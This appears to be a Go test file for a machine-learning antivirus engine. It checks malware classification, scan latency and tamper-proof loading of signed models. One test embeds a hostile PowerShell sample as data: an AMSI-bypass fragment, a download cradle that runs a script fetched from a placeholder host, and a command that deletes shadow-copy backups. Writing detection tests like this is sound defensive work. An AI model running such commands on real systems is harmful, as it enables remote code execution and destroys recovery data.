package mlav

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"
	"time"

	"sentinel/pkg/common"
)

func TestMLAV_ClassificationAndLatency(t *testing.T) {
	eng := NewEngine()

	// Malicious-looking unsigned script with AMSI bypass + download cradle.
	badScript := []byte(`$a='AmsiUtils'; IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/x.ps1'); vssadmin delete shadows /all /quiet`)
	t0 := time.Now()
	predBad := eng.ClassifyBytes(`C:\Temp\drop.ps1`, badScript, SignatureHint{Checked: true, Valid: false})
	elapsed := time.Since(t0)
	if predBad.Verdict != "malicious" {
		t.Fatalf("expected malicious script verdict, got %+v", predBad)
	}
	if elapsed > 10*time.Millisecond {
		t.Fatalf("expected <10ms offline scan latency, got %s", elapsed)
	}

	// Synthetic high-entropy unsigned PE-like payload with injection/ransom API strings.
	badPE := make([]byte, 8192)
	badPE[0], badPE[1] = 'M', 'Z'
	_, _ = rand.Read(badPE[128:4096])
	copy(badPE[4096:], []byte("VirtualAllocEx WriteProcessMemory CreateRemoteThread CryptEncrypt UPX0"))
	predPE := eng.ClassifyBytes(`C:\Temp\payload.exe`, badPE, SignatureHint{Checked: true, Valid: false})
	if predPE.Score < 0.70 {
		t.Fatalf("expected malicious PE score >= 0.70, got %.3f (%+v)", predPE.Score, predPE)
	}

	// Benign signed binary should stay clean (0 FP).
	cleanPE := make([]byte, 4096)
	cleanPE[0], cleanPE[1] = 'M', 'Z'
	copy(cleanPE[128:], "Microsoft Corporation signed utility routine help version info text")
	predClean := eng.ClassifyBytes(`C:\Program Files\Vendor\app.exe`, cleanPE, SignatureHint{Checked: true, Valid: true, Signer: "Microsoft Corporation"})
	if predClean.Verdict != "benign" {
		t.Fatalf("expected benign verdict on signed app, got %+v", predClean)
	}
}

func TestMLAV_LoadSignedModel(t *testing.T) {
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	pubHex := hex.EncodeToString(pub)
	privHex := hex.EncodeToString(priv)

	m := DefaultModel()
	m.Signature = ""
	unsignedBytes, _ := json.Marshal(m)
	sig, err := common.SignEd25519(privHex, unsignedBytes)
	if err != nil {
		t.Fatal(err)
	}
	m.Signature = sig

	dir := t.TempDir()
	path := filepath.Join(dir, "model.json")
	signedBytes, _ := json.Marshal(m)
	if err := os.WriteFile(path, signedBytes, 0600); err != nil {
		t.Fatal(err)
	}

	loaded, err := LoadSignedModel(path, pubHex)
	if err != nil || loaded.Version != m.Version {
		t.Fatalf("expected valid signed model load, got err=%v", err)
	}

	// Tamper with threshold -> must fail signature verification.
	m.ThresholdMalicious = 0.99
	tamperedBytes, _ := json.Marshal(m)
	_ = os.WriteFile(path, tamperedBytes, 0600)
	if _, err := LoadSignedModel(path, pubHex); err == nil {
		t.Fatalf("expected signature rejection on tampered model")
	}
}
